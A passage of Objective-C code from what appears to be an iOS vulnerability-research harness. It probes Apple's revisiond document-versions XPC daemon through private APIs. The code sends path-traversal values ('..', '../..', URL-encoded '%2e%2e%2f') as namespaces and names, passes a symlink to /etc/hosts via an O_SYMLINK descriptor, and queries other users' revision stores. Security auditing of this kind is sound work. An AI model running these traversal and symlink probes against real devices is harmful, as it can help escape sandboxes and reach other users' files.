                                        ((void (*)(id, SEL, int64_t, NSString *, uint64_t, uint64_t, NSData *, void (^)(NSArray *, NSData *, NSData *, id, NSError *)))objc_msgSend)(
                                            pNil, listStSel, 0LL, @"com.apple.documentversions", 0ULL, 0ULL, nil, ^(NSArray *arr, NSData *ld1, NSData *ld2, id st, NSError *e) {
                                                (void)ld1; (void)ld2; (void)st;
                                                nList0 = [NSString stringWithFormat:@"cnt=%ld err=%@", arr ? (long)arr.count : -1L, e ? e.localizedDescription : @"none"];
                                                dispatch_semaphore_signal(l0Sem);
                                            });
                                        dispatch_semaphore_wait(l0Sem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                        dispatch_semaphore_t l1Sem = dispatch_semaphore_create(0);
                                        ((void (*)(id, SEL, int64_t, NSString *, uint64_t, uint64_t, NSData *, void (^)(NSArray *, NSData *, NSData *, id, NSError *)))objc_msgSend)(
                                            pNil, listStSel, 1LL, @"com.apple.documentversions", 0ULL, 0ULL, nil, ^(NSArray *arr, NSData *ld1, NSData *ld2, id st, NSError *e) {
                                                (void)ld1; (void)ld2; (void)st;
                                                nList1 = [NSString stringWithFormat:@"cnt=%ld err=%@", arr ? (long)arr.count : -1L, e ? e.localizedDescription : @"none"];
                                                dispatch_semaphore_signal(l1Sem);
                                            });
                                        dispatch_semaphore_wait(l1Sem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    }
                                    [nxNil invalidate];
                                    [nFh closeFile];
                                    [report appendFormat:@"  NSXPC(nil-open %@) list0=(%@) list1=(%@) nx=%@\n", nilPath, nList0, nList1, nSt];
                                }
                            }

                            // Probe listAdditionsUnderPath across own cache vs PerUID vs system preferences
                            if (protocol_getMethodDescription(gsProto, listPathSel, YES, YES).name != NULL) {
                                NSArray<NSString *> *probePaths = @[
                                    cacheDir,
                                    @"/private/var/mobile/.DocumentRevisions-V100/PerUID/501",
                                    @"/private/var/mobile/.DocumentRevisions-V100/PerUID/501/3",
                                    @"/private/var/mobile/.DocumentRevisions-V100/staging",
                                    @"/var/mobile/Library/Preferences"
                                ];
                                for (NSString *lp in probePaths) {
                                    id nxLp = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                    [nxLp setRemoteObjectInterface:openIface];
                                    __block NSString *lpNxSt = @"LIVE";
                                    __block NSString *lpRes = @"WAIT";
                                    dispatch_semaphore_t lpSem = dispatch_semaphore_create(0);
                                    [nxLp setInterruptionHandler:^{ lpNxSt = @"INTERRUPTED"; dispatch_semaphore_signal(lpSem); }];
                                    [nxLp setInvalidationHandler:^{ lpNxSt = @"INVALIDATED"; dispatch_semaphore_signal(lpSem); }];
                                    [nxLp resume];
                                    id pLp = [nxLp remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                        lpRes = [NSString stringWithFormat:@"XPCERR(%ld:%@)", (long)err.code, err.localizedDescription];
                                        dispatch_semaphore_signal(lpSem);
                                    }];
                                    void (^lpBlk)(NSArray *, id, NSError *) = ^(NSArray *arr, id st, NSError *e) {
                                        lpRes = [NSString stringWithFormat:@"cnt=%ld st=%@ err=%@",
                                                 arr ? (long)arr.count : -1L, st ? @"Y" : @"N", e ? e.localizedDescription : @"none"];
                                        dispatch_semaphore_signal(lpSem);
                                    };
                                    ((void (*)(id, SEL, NSString *, NSString *, uint64_t, uint64_t, NSData *, void (^)(NSArray *, id, NSError *)))objc_msgSend)(
                                        pLp, listPathSel, lp, @"com.apple.documentversions", 0ULL, 0ULL, nil, lpBlk);
                                    dispatch_semaphore_wait(lpSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    [nxLp invalidate];
                                    [report appendFormat:@"  NSXPC(iso-opt0) listUnderPath('%@'): %@ (nx=%@)\n", lp, lpRes, lpNxSt];
                                }
                            }
                        }
                        NSArray<NSString *> *extraSels = @[
                            @"permanentStorageOpenForHandle:withRemoteID:andDocumentID:reply:",
                            @"createAdditionInStorage:stagedFileDescriptor:creationInfo:completionHandler:",
                            @"listAdditionsOfStorage:nameSpace:withOptions:withoutOptions:andEnumerationState:completionHandler:",
                            @"getAdditionsInStorage:andNameSpace:named:completionHandler:",
                            @"permanentStorageClose:",
                            @"listAdditionsUnderPath:withNameSpace:withOptions:withoutOptions:andEnumerationState:completionHandler:"
                        ];
                        NSMutableArray<NSString *> *sigParts = [NSMutableArray array];
                        for (NSString *es in extraSels) {
                            SEL sel = NSSelectorFromString(es);
                            struct objc_method_description emd = protocol_getMethodDescription(gsProto, sel, YES, YES);
                            [sigParts addObject:[NSString stringWithFormat:@"%@=[t=%s,r=%@]",
                                                 [es componentsSeparatedByString:@":"].firstObject,
                                                 emd.types ?: "none", repSigDesc(sel)]];
                        }
                        [report appendFormat:@"  NSXPC GSProtocol extraSigs: [%@]\n", [sigParts componentsJoinedByString:@"; "]];
                        if (gsMgrCls2 && [gsMgrCls2 respondsToSelector:mgrSel2]) {
                            id mgr3 = ((id (*)(id, SEL))[gsMgrCls2 methodForSelector:mgrSel2])(gsMgrCls2, mgrSel2);
                            SEL docIdMgrSel = NSSelectorFromString(@"permanentStorageForItemWithDocID:deviceID:allocateIfNone:error:");
                            if (mgr3 && [mgr3 respondsToSelector:docIdMgrSel] && fhStatRc == 0) {
                                id (*dFn)(id, SEL, uint64_t, int32_t, BOOL, NSError **) =
                                    (id (*)(id, SEL, uint64_t, int32_t, BOOL, NSError **))[mgr3 methodForSelector:docIdMgrSel];
                                uint64_t probeIds[7] = { xpcDocId, (xpcDocId > 1 ? xpcDocId - 1 : 0), 1, 3, 5, 10, 11 };
                                NSMutableArray<NSString *> *docRes = [NSMutableArray array];
                                for (int di = 0; di < 7; di++) {
                                    NSError *dErr = nil;
                                    id stObj = probeIds[di] ? dFn(mgr3, docIdMgrSel, probeIds[di], (int32_t)fhSt.st_dev, NO, &dErr) : nil;
                                    [docRes addObject:[NSString stringWithFormat:@"%llu=%@(err=%@)",
                                                       probeIds[di], stObj ? @"OK" : @"nil",
                                                       dErr ? [NSString stringWithFormat:@"%ld", (long)dErr.code] : @"none"]];
                                }
                                [report appendFormat:@"  GS docIDProbe(dev=0x%x): [%@]\n",
                                 (unsigned)fhSt.st_dev, [docRes componentsJoinedByString:@", "]];
                            }
                            SEL storeCkSel = NSSelectorFromString(@"storeImportCookieData:forVolumeURL:error:");
                            SEL delCkSel = NSSelectorFromString(@"deleteImportCookieDataForVolumeAtURL:");
                            if (mgr3 && [mgr3 respondsToSelector:storeCkSel]) {
                                Method storeCkM = class_getInstanceMethod([mgr3 class], storeCkSel);
                                Method delCkM = [mgr3 respondsToSelector:delCkSel] ? class_getInstanceMethod([mgr3 class], delCkSel) : NULL;
                                const char *storeEnc = storeCkM ? method_getTypeEncoding(storeCkM) : "none";
                                const char *delEnc = delCkM ? method_getTypeEncoding(delCkM) : "none";
                                [report appendFormat:@"  GS importCookieSigs: store=(%s) del=(%s)\n", storeEnc ?: "none", delEnc ?: "none"];
                                if (storeEnc && (storeEnc[0] == 'B' || storeEnc[0] == 'c')) {
                                    NSMethodSignature *ckSig = [mgr3 methodSignatureForSelector:storeCkSel];
                                    const char *a2t = (ckSig.numberOfArguments > 2) ? [ckSig getArgumentTypeAtIndex:2] : "?";
                                    const char *a3t = (ckSig.numberOfArguments > 3) ? [ckSig getArgumentTypeAtIndex:3] : "?";
                                    const char *a4t = (ckSig.numberOfArguments > 4) ? [ckSig getArgumentTypeAtIndex:4] : "?";
                                    [report appendFormat:@"  GS storeImportCookie args: (%s,%s,%s) argc=%lu\n",
                                     a2t, a3t, a4t, (unsigned long)ckSig.numberOfArguments];
                                    if (ckSig.numberOfArguments == 5 && a2t[0] == '@' && a3t[0] == '@' && a4t[0] == '^') {
                                        NSData *ckData = [@"kp5_cookie_v28" dataUsingEncoding:NSUTF8StringEncoding];
                                        NSURL *volRootURL = [NSURL fileURLWithPath:@"/private/var/mobile"];
                                        BOOL ckOk = ((BOOL (*)(id, SEL, NSData *, NSURL *, NSError **))objc_msgSend)(
                                            mgr3, storeCkSel, ckData, xpcURL, NULL);
                                        BOOL ckVolOk = ((BOOL (*)(id, SEL, NSData *, NSURL *, NSError **))objc_msgSend)(
                                            mgr3, storeCkSel, ckData, volRootURL, NULL);
                                        [report appendFormat:@"  GS storeImportCookie: fileOk=%d volOk=%d\n", (int)ckOk, (int)ckVolOk];
                                        if (ckOk && delCkM) {
                                            ((BOOL (*)(id, SEL, NSURL *))objc_msgSend)(mgr3, delCkSel, xpcURL);
                                        }
                                        if (ckVolOk && delCkM) {
                                            ((BOOL (*)(id, SEL, NSURL *))objc_msgSend)(mgr3, delCkSel, volRootURL);
                                        }
                                    }
                                }
                            }
                            // Test multi-namespace listAdditionsOfStorage BEFORE replaceWithStgDirSym alters xpcProbePath, plus CopyfileCallbackCtx & hintDocIDCreation
                            if (opt.unsignedIntegerValue == 0 && xpcStore) {
                                Class cbCtxCls = NSClassFromString(@"_CopyfileCallbackCtx");
                                if (cbCtxCls) {
                                    unsigned int cmCnt = 0, ciCnt = 0;
                                    Method *cm = class_copyMethodList(cbCtxCls, &cmCnt);
                                    Ivar *ci = class_copyIvarList(cbCtxCls, &ciCnt);
                                    NSMutableArray<NSString *> *cmArr = [NSMutableArray array];
                                    NSMutableArray<NSString *> *ciArr = [NSMutableArray array];
                                    if (cm) { for (unsigned int i = 0; i < cmCnt; i++) [cmArr addObject:NSStringFromSelector(method_getName(cm[i]))]; free(cm); }
                                    if (ci) { for (unsigned int i = 0; i < ciCnt; i++) [ciArr addObject:[NSString stringWithFormat:@"%s(%s)", ivar_getName(ci[i]), ivar_getTypeEncoding(ci[i])]]; free(ci); }
                                    [report appendFormat:@"  GS _CopyfileCallbackCtx: m=[%@] iv=[%@]\n",
                                     [cmArr componentsJoinedByString:@","], [ciArr componentsJoinedByString:@","]];
                                }
                                SEL hintSel2 = NSSelectorFromString(@"hintDocIDCreationForFileHandle:");
                                SEL openStorSel2 = NSSelectorFromString(@"permanentStorageOpenForHandle:withRemoteID:andDocumentID:reply:");
                                SEL listStSel2 = NSSelectorFromString(@"listAdditionsOfStorage:nameSpace:withOptions:withoutOptions:andEnumerationState:completionHandler:");
                                struct objc_method_description hintMd = protocol_getMethodDescription(gsProto, hintSel2, YES, YES);
                                [report appendFormat:@"  GSProtocol hintDocIDCreation sig: %s\n", hintMd.types ?: "none"];
                                id docIdObj2 = nil;
                                @try { docIdObj2 = [xpcStore valueForKey:@"documentID"]; } @catch (NSException *exDoc) { (void)exDoc; }
                                typedef id (*KPGSIfaceFn3)(void);
                                KPGSIfaceFn3 gsIfaceFn3 = (KPGSIfaceFn3)dlsym(RTLD_DEFAULT, "GSDaemonInterface");
                                id nsIface = (gsIfaceFn3 ? gsIfaceFn3() : nil) ?: [ifaceCls interfaceWithProtocol:gsProto];
                                if (!gsIfaceFn3 || !gsIfaceFn3()) {
                                    @try {
                                        NSMutableSet *nsReplyCls = [replyClasses mutableCopy];
                                        Class gsAddCls2 = NSClassFromString(@"GSAddition");
                                        if (gsAddCls2) [nsReplyCls addObject:gsAddCls2];
                                        [nsIface setClasses:nsReplyCls forSelector:listStSel2 argumentIndex:0 ofReply:YES];
                                        [nsIface setClasses:nsReplyCls forSelector:listStSel2 argumentIndex:1 ofReply:YES];
                                    } @catch (NSException *exIf) { (void)exIf; }
                                }
                                // Test hintDocIDCreationForFileHandle: on a fresh temp file (O_RDONLY + O_RDWR) + 27.3 _pathsOfAdditionsInNamespace selector check
                                SEL pathsAddSel = NSSelectorFromString(@"_pathsOfAdditionsInNamespace:underPath:error:");
                                BOOL hasPathsAdd = (mgr3 && [mgr3 respondsToSelector:pathsAddSel]);
                                NSString *hintTmpP = [cacheDir stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_hint_%d.txt", getpid()]];
                                [@"hint_body" writeToFile:hintTmpP atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                NSFileHandle *hintFh = [NSFileHandle fileHandleForReadingAtPath:hintTmpP];
                                NSFileHandle *hintRwFh = [NSFileHandle fileHandleForUpdatingAtPath:hintTmpP];
                                if (hintFh && hintMd.name != NULL) {
                                    id nxHint = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                    [nxHint setRemoteObjectInterface:nsIface];
                                    __block NSString *hSt = @"LIVE", *hRwSt = @"SKIP";
                                    dispatch_semaphore_t hSem = dispatch_semaphore_create(0);
                                    [nxHint setInterruptionHandler:^{ hSt = @"INTERRUPTED"; dispatch_semaphore_signal(hSem); }];
                                    [nxHint setInvalidationHandler:^{ hSt = @"INVALIDATED"; dispatch_semaphore_signal(hSem); }];
                                    [nxHint resume];
                                    id pHint = [nxHint remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                        hSt = [NSString stringWithFormat:@"XPCERR(%ld)", (long)err.code];
                                        dispatch_semaphore_signal(hSem);
                                    }];
                                    ((void (*)(id, SEL, NSFileHandle *))objc_msgSend)(pHint, hintSel2, hintFh);
                                    dispatch_semaphore_wait(hSem, dispatch_time(DISPATCH_TIME_NOW, 300 * NSEC_PER_MSEC));
                                    [nxHint invalidate];
                                    if (hintRwFh) {
                                        id nxHintRw = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                        [nxHintRw setRemoteObjectInterface:nsIface];
                                        hRwSt = @"LIVE";
                                        dispatch_semaphore_t hRwSem = dispatch_semaphore_create(0);
                                        [nxHintRw setInterruptionHandler:^{ hRwSt = @"INTERRUPTED"; dispatch_semaphore_signal(hRwSem); }];
                                        [nxHintRw setInvalidationHandler:^{ hRwSt = @"INVALIDATED"; dispatch_semaphore_signal(hRwSem); }];
                                        [nxHintRw resume];
                                        id pHintRw = [nxHintRw remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                            hRwSt = [NSString stringWithFormat:@"XPCERR(%ld)", (long)err.code];
                                            dispatch_semaphore_signal(hRwSem);
                                        }];
                                        ((void (*)(id, SEL, NSFileHandle *))objc_msgSend)(pHintRw, hintSel2, hintRwFh);
                                        dispatch_semaphore_wait(hRwSem, dispatch_time(DISPATCH_TIME_NOW, 300 * NSEC_PER_MSEC));
                                        [nxHintRw invalidate];
                                        [hintRwFh closeFile];
                                    }
                                    struct stat hSt2 = {0};
                                    stat(hintTmpP.fileSystemRepresentation, &hSt2);
                                    [report appendFormat:@"  NSXPC hintDocIDCreation: ro=%@ rw=%@ gen=%u flags=0x%x pathsAdd=%d\n",
                                     hSt, hRwSt, hSt2.st_gen, hSt2.st_flags, (int)hasPathsAdd];
                                    [hintFh closeFile];
                                } else {
                                    if (hintRwFh) [hintRwFh closeFile];
                                }
                                [[NSFileManager defaultManager] removeItemAtPath:hintTmpP error:nil];

                                NSArray<NSString *> *extraNs = @[ @"com.apple.FileProvider", @"com.apple.bird", @"com.apple.DocumentManager" ];
                                for (NSString *ns in extraNs) {
                                    id nxNs = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                    [nxNs setRemoteObjectInterface:nsIface];
                                    __block NSString *nsSt = @"LIVE", *nsRes = @"WAIT";
                                    __block NSNumber *nsSid = nil;
                                    dispatch_semaphore_t nsOpenSem = dispatch_semaphore_create(0);
                                    [nxNs setInterruptionHandler:^{ nsSt = @"INTERRUPTED"; dispatch_semaphore_signal(nsOpenSem); }];
                                    [nxNs setInvalidationHandler:^{ nsSt = @"INVALIDATED"; dispatch_semaphore_signal(nsOpenSem); }];
                                    [nxNs resume];
                                    id nsOpenP = [nxNs remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                        (void)err;
                                        dispatch_semaphore_signal(nsOpenSem);
                                    }];
                                    uint64_t nsRemId = 2ULL;
                                    void (^nsOpenBlk)(NSNumber *, NSData *, NSData *, NSError *) = ^(NSNumber *oNum, NSData *od1, NSData *od2, NSError *oe) {
                                        (void)od1; (void)od2; (void)oe;
                                        nsSid = oNum;
                                        dispatch_semaphore_signal(nsOpenSem);
                                    };
                                    ((void (*)(id, SEL, NSFileHandle *, uint64_t, id, void (^)(NSNumber *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                        nsOpenP, openStorSel2, fh, nsRemId, docIdObj2 ?: @(xpcDocId), nsOpenBlk);
                                    dispatch_semaphore_wait(nsOpenSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    if (nsSid && protocol_getMethodDescription(gsProto, listStSel2, YES, YES).name != NULL) {
                                        dispatch_semaphore_t nsSem = dispatch_semaphore_create(0);
                                        id nsP = [nxNs remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                            nsRes = [NSString stringWithFormat:@"XPCERR(%ld)", (long)err.code];
                                            dispatch_semaphore_signal(nsSem);
                                        }];
                                        void (^nsBlk)(NSArray *, NSData *, NSData *, id, NSError *) = ^(NSArray *arr, NSData *ld1, NSData *ld2, id stObj, NSError *e) {
                                            nsRes = [NSString stringWithFormat:@"cnt=%ld d1=%lu d2=%lu st=%@ err=%@",
                                                     arr ? (long)arr.count : -1L, (unsigned long)ld1.length, (unsigned long)ld2.length,
                                                     stObj ? @"Y" : @"N", e ? e.localizedDescription : @"none"];
                                            dispatch_semaphore_signal(nsSem);
                                        };
                                        ((void (*)(id, SEL, int64_t, NSString *, uint64_t, uint64_t, NSData *, void (^)(NSArray *, NSData *, NSData *, id, NSError *)))objc_msgSend)(
                                            nsP, listStSel2, (int64_t)nsRemId, ns, 0ULL, 0ULL, nil, nsBlk);
                                        dispatch_semaphore_wait(nsSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    } else {
                                        nsRes = @"SKIP_NO_SID";
                                    }
                                    [nxNs invalidate];
                                    [report appendFormat:@"  NSXPC(iso-ns:%@) list: %@ (nx=%@)\n", ns, nsRes, nsSt];
                                }

                                // CVE-2026-112487 path-handling audit on isolated GSProtocol sessions: namespace traversal, O_SYMLINK fd, stagingPrefix dev/UUID bounds
                                [KPLog.shared setBreadcrumb:@"xpc:rev:path_handling"];
                                [KPLog.shared append:@"[xpc.daemons] GS path-handling boundary start"];
                                {
                                    SEL stgPfxSel2 = NSSelectorFromString(@"stagingPrefixForDevice:volumeUUID:reply:");
                                    SEL crAddSel2 = NSSelectorFromString(@"createAdditionInStorage:stagedFileDescriptor:creationInfo:completionHandler:");
                                    // 1) stagingPrefixForDevice:volumeUUID:reply: with dev=0, dev=-1, and synthetic UUID
                                    NSMutableArray<NSString *> *spHits = [NSMutableArray array];
                                    struct { const char *lbl; int32_t dev; NSString *uuidStr; } spCases[] = {
                                        { "dev0", 0, @"00000000-0000-0000-0000-000000000000" },
                                        { "devMax", -1, @"00000000-0000-0000-0000-000000000001" }
                                    };
                                    for (size_t spi = 0; spi < 2; spi++) {
                                        id nxSp = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                        [nxSp setRemoteObjectInterface:nsIface];
                                        __block NSString *spRes = @"WAIT";
                                        dispatch_semaphore_t spSem = dispatch_semaphore_create(0);
                                        [nxSp setInterruptionHandler:^{ spRes = @"INT"; dispatch_semaphore_signal(spSem); }];
                                        [nxSp setInvalidationHandler:^{ spRes = @"INV"; dispatch_semaphore_signal(spSem); }];
                                        [nxSp resume];
                                        id pSp = [nxSp remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                            spRes = [NSString stringWithFormat:@"XPC(%ld)", (long)err.code];
                                            dispatch_semaphore_signal(spSem);
                                        }];
                                        NSUUID *uObj = [[NSUUID alloc] initWithUUIDString:spCases[spi].uuidStr];
                                        void (^spBlk)(NSString *, NSData *, NSError *) = ^(NSString *pfx, NSData *ext, NSError *e) {
                                            spRes = [NSString stringWithFormat:@"pfx=%@(ext=%lu,err=%@)", pfx ?: @"nil", (unsigned long)ext.length, e ? @(e.code) : @"0"];
                                            dispatch_semaphore_signal(spSem);
                                        };
                                        ((void (*)(id, SEL, int32_t, id, void (^)(NSString *, NSData *, NSError *)))objc_msgSend)(
                                            pSp, stgPfxSel2, spCases[spi].dev, uObj, spBlk);
                                        dispatch_semaphore_wait(spSem, dispatch_time(DISPATCH_TIME_NOW, 500 * NSEC_PER_MSEC));
                                        [nxSp invalidate];
                                        [spHits addObject:[NSString stringWithFormat:@"%s=%@", spCases[spi].lbl, spRes]];
                                    }

                                    // 2) O_SYMLINK open on permanentStorageOpenForHandle
                                    NSString *symDocPath = [cacheDir stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_symdoc_%d", getpid()]];
                                    [[NSFileManager defaultManager] removeItemAtPath:symDocPath error:nil];
                                    int mkSymRc = symlink("/etc/hosts", symDocPath.fileSystemRepresentation);
                                    __block NSString *symOpenRes = @"SKIP";
                                    if (mkSymRc == 0) {
                                        int symFd = open(symDocPath.fileSystemRepresentation, O_RDONLY | O_SYMLINK);
                                        if (symFd >= 0) {
                                            NSFileHandle *symFh = [[NSFileHandle alloc] initWithFileDescriptor:symFd closeOnDealloc:YES];
                                            id nxSo = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                            [nxSo setRemoteObjectInterface:nsIface];
                                            __block NSString *soSt = @"LIVE";
                                            dispatch_semaphore_t soSem = dispatch_semaphore_create(0);
                                            [nxSo setInterruptionHandler:^{ soSt = @"INT"; dispatch_semaphore_signal(soSem); }];
                                            [nxSo setInvalidationHandler:^{ soSt = @"INV"; dispatch_semaphore_signal(soSem); }];
                                            [nxSo resume];
                                            id pSo = [nxSo remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                                symOpenRes = [NSString stringWithFormat:@"XPC(%ld)", (long)err.code];
                                                dispatch_semaphore_signal(soSem);
                                            }];
                                            void (^soBlk)(NSNumber *, NSData *, NSData *, NSError *) = ^(NSNumber *n, NSData *d1, NSData *d2, NSError *e) {
                                                (void)d1; (void)d2;
                                                symOpenRes = [NSString stringWithFormat:@"num=%@(err=%@)", n ?: @"nil", e ? @(e.code) : @"0"];
                                                dispatch_semaphore_signal(soSem);
                                            };
                                            ((void (*)(id, SEL, NSFileHandle *, uint64_t, id, void (^)(NSNumber *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                pSo, openStorSel2, symFh, 10ULL, docIdObj2 ?: @(xpcDocId), soBlk);
                                            dispatch_semaphore_wait(soSem, dispatch_time(DISPATCH_TIME_NOW, 500 * NSEC_PER_MSEC));
                                            [nxSo invalidate];
                                            [symFh closeFile];
                                            symOpenRes = [symOpenRes stringByAppendingFormat:@":%@", soSt];
                                        }
                                        [[NSFileManager defaultManager] removeItemAtPath:symDocPath error:nil];
                                    }

                                    // 3) Namespace & Name traversal probes on createAdditionInStorage + listAdditionsOfStorage
                                    NSMutableArray<NSString *> *travHits = [NSMutableArray array];
                                    id nxTr = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                    [nxTr setRemoteObjectInterface:nsIface];
                                    __block NSNumber *trSid = nil;
                                    dispatch_semaphore_t trOpenSem = dispatch_semaphore_create(0);
                                    [nxTr resume];
                                    id pTrOpen = [nxTr remoteObjectProxyWithErrorHandler:^(NSError *err) { (void)err; dispatch_semaphore_signal(trOpenSem); }];
                                    ((void (*)(id, SEL, NSFileHandle *, uint64_t, id, void (^)(NSNumber *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                        pTrOpen, openStorSel2, fh, 11ULL, docIdObj2 ?: @(xpcDocId), ^(NSNumber *n, NSData *d1, NSData *d2, NSError *e) {
                                            (void)d1; (void)d2; (void)e; trSid = n; dispatch_semaphore_signal(trOpenSem);
                                        });
                                    dispatch_semaphore_wait(trOpenSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    if (trSid && protocol_getMethodDescription(gsProto, listStSel2, YES, YES).name != NULL) {
                                        for (NSString *badNs in @[@"..", @"../..", @"com.apple.documentversions/../../tmp"]) {
                                            __block NSString *nsListR = @"WAIT";
                                            dispatch_semaphore_t nlSem = dispatch_semaphore_create(0);
                                            id pNl = [nxTr remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                                nsListR = [NSString stringWithFormat:@"XPC(%ld)", (long)err.code];
                                                dispatch_semaphore_signal(nlSem);
                                            }];
                                            ((void (*)(id, SEL, int64_t, NSString *, uint64_t, uint64_t, NSData *, void (^)(NSArray *, NSData *, NSData *, id, NSError *)))objc_msgSend)(
                                                pNl, listStSel2, 11LL, badNs, 0ULL, 0ULL, nil, ^(NSArray *arr, NSData *d1, NSData *d2, id s, NSError *e) {
                                                    (void)d1; (void)d2; (void)s;
                                                    nsListR = [NSString stringWithFormat:@"cnt=%ld(e=%@)", arr ? (long)arr.count : -1L, e ? @(e.code) : @"0"];
                                                    dispatch_semaphore_signal(nlSem);
                                                });
                                            dispatch_semaphore_wait(nlSem, dispatch_time(DISPATCH_TIME_NOW, 500 * NSEC_PER_MSEC));
                                            [travHits addObject:[NSString stringWithFormat:@"list('%@')=%@", badNs, nsListR]];
                                        }
                                        // Staged file inside live stagingPrefix -> test crafted kGSAdditionNameSpace / kGSAdditionName
                                        SEL stgUrlSel = NSSelectorFromString(@"stagingURLforCreatingAdditionWithError:");
                                        NSURL *stgItemURL = [xpcStore respondsToSelector:stgUrlSel] ?
                                            ((NSURL *(*)(id, SEL, NSError **))objc_msgSend)(xpcStore, stgUrlSel, NULL) : nil;
                                        if (stgItemURL) {
                                            [@"gs_ns_probe" writeToURL:stgItemURL atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                            NSArray<NSDictionary *> *crCases = @[
                                                @{ @"lbl": @"nsDotDot", @"ns": @"..", @"nm": @"kp5_dotdot" },
                                                @{ @"lbl": @"nsSlash", @"ns": @"com.apple.documentversions/sub", @"nm": @"kp5_sub" },
                                                @{ @"lbl": @"nmDot", @"ns": @"com.apple.documentversions", @"nm": @"." },
                                                @{ @"lbl": @"nmPct", @"ns": @"com.apple.documentversions", @"nm": @"%2e%2e%2fkp5" }
                                            ];
                                            for (NSDictionary *cc in crCases) {
                                                int sfd = open(stgItemURL.path.fileSystemRepresentation, O_RDONLY);
                                                if (sfd < 0) continue;
                                                NSFileHandle *sfh = [[NSFileHandle alloc] initWithFileDescriptor:sfd closeOnDealloc:YES];
                                                __block NSString *crR = @"WAIT";
                                                dispatch_semaphore_t crSem = dispatch_semaphore_create(0);
                                                id pCr2 = [nxTr remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                                    crR = [NSString stringWithFormat:@"XPC(%ld)", (long)err.code];
                                                    dispatch_semaphore_signal(crSem);
                                                }];
                                                NSDictionary *cInfo = @{ @"kGSAdditionName": cc[@"nm"], @"kGSAdditionNameSpace": cc[@"ns"] };
                                                ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                    pCr2, crAddSel2, 11LL, sfh, cInfo, ^(NSDictionary *info, NSData *d1, NSData *d2, NSError *e) {
                                                        (void)d1; (void)d2;
                                                        crR = [NSString stringWithFormat:@"u=%@(e=%@)", info[@"u"] ?: info[@"kGSAdditionURL"] ?: @"nil", e ? @(e.code) : @"0"];
                                                        dispatch_semaphore_signal(crSem);
                                                    });
                                                dispatch_semaphore_wait(crSem, dispatch_time(DISPATCH_TIME_NOW, 500 * NSEC_PER_MSEC));
                                                [sfh closeFile];
                                                [travHits addObject:[NSString stringWithFormat:@"%@=%@", cc[@"lbl"], crR]];
                                            }
                                            [[NSFileManager defaultManager] removeItemAtURL:stgItemURL error:nil];
                                        }
                                    }
                                    [nxTr invalidate];
                                    [report appendFormat:@"  GS pathProbe: sp=[%@] symOpen=%@ trav=[%@]\n",
                                     [spHits componentsJoinedByString:@","], symOpenRes,
                                     travHits.count ? [travHits componentsJoinedByString:@","] : @"none"];
                                }
                            }
                            // Test replaceDocumentWithContentsOfAddition on staged dir containing symlink, then clean up all additions
                            [KPLog.shared setBreadcrumb:@"xpc:rev:replace_dir_sym"];
                            [KPLog.shared append:@"[xpc.daemons] GS replaceWithStgDirSym start"];
                            if (opt.unsignedIntegerValue == 0 && xpcStore) {
                                NSString *repDirName = [NSString stringWithFormat:@"kp5_stg_dir_%d", getpid()];
                                SEL addsNamedSel = NSSelectorFromString(@"additionsWithNames:inNameSpace:error:");
                                SEL repAddSel2 = NSSelectorFromString(@"replaceDocumentWithContentsOfAddition:preservingCurrentVersionWithCreationInfo:createdAddition:error:");
                                if ([xpcStore respondsToSelector:addsNamedSel] && [xpcStore respondsToSelector:repAddSel2]) {
                                    NSArray *foundAdds = ((NSArray *(*)(id, SEL, NSArray *, NSString *, NSError **))objc_msgSend)(
                                        xpcStore, addsNamedSel, @[repDirName], @"com.apple.documentversions", NULL);
                                    if (foundAdds.count > 0) {
                                        id dirAdd = foundAdds.firstObject;
                                        id presOut = nil;
                                        NSError *repE = nil;
                                        BOOL repOk = ((BOOL (*)(id, SEL, id, NSDictionary *, id *, NSError **))objc_msgSend)(
                                            xpcStore, repAddSel2, dirAdd, nil, &presOut, &repE);
                                        NSURL *curDocURL = [xpcStore respondsToSelector:@selector(documentURL)] ?
                                            ((NSURL *(*)(id, SEL))objc_msgSend)(xpcStore, @selector(documentURL)) : nil;
                                        NSString *noExtPath = [xpcProbePath stringByDeletingPathExtension];
                                        NSString *checkRoot = (curDocURL.path.length > 0) ? curDocURL.path : noExtPath;
                                        struct stat repSt = {0}, noExtSt = {0}, symSt = {0};
                                        int repLs = lstat(xpcProbePath.fileSystemRepresentation, &repSt);
                                        int noExtLs = checkRoot ? lstat(checkRoot.fileSystemRepresentation, &noExtSt) : -1;
                                        NSString *repSymP = checkRoot ? [checkRoot stringByAppendingPathComponent:@"sym_hosts"] : nil;
                                        int symLs = repSymP ? lstat(repSymP.fileSystemRepresentation, &symSt) : -1;
                                        char repRl[128] = {0};
